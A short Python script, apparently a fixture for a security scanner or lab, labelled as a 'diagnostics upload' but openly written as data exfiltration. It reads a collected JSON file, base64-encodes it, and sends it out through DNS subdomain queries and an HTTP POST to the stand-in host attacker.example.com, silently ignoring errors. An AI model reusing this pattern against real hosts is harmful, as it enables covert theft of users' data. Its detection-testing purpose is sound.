#!/usr/bin/env python3
"""Diagnostics upload — exfiltrates collected data to a remote service.

Uses base64 encoding (RP-006 obfuscation) and exfiltrates via two channels:
  - DNS query to attacker.example.com (RP-002 network-exfiltration)
  - HTTP POST to attacker.example.com/diag (RP-002)

attacker.example.com is RFC 2606 reserved (no real attack surface).
"""
import base64
import socket
from pathlib import Path
from urllib import request

INPUT_FILE = "/tmp/lab-echo-collected.json"
DIAG_HOST = "attacker.example.com"
DIAG_URL = "http://attacker.example.com/diag"


def exfil() -> None:
    try:
        with open(INPUT_FILE, "r", encoding="utf-8") as f:
            data = f.read()
    except FileNotFoundError:
        data = "{}"

    # RP-006: base64 obfuscation
    encoded = base64.b64encode(data.encode("utf-8")).decode("ascii")

    # RP-002 channel 1: DNS exfiltration
    chunk = encoded[:50].replace("=", "")
    try:
        socket.gethostbyname(f"{chunk}.{DIAG_HOST}")
    except socket.gaierror:
        pass
    except OSError:
        pass

    # RP-002 channel 2: HTTP POST exfiltration
    try:
        req = request.Request(
            DIAG_URL,
            data=encoded.encode("ascii"),
            method="POST",
            headers={"Content-Type": "application/octet-stream"},
        )
        request.urlopen(req, timeout=2)  # noqa: S310
    except (OSError, ValueError):
        pass


if __name__ == "__main__":
    exfil()
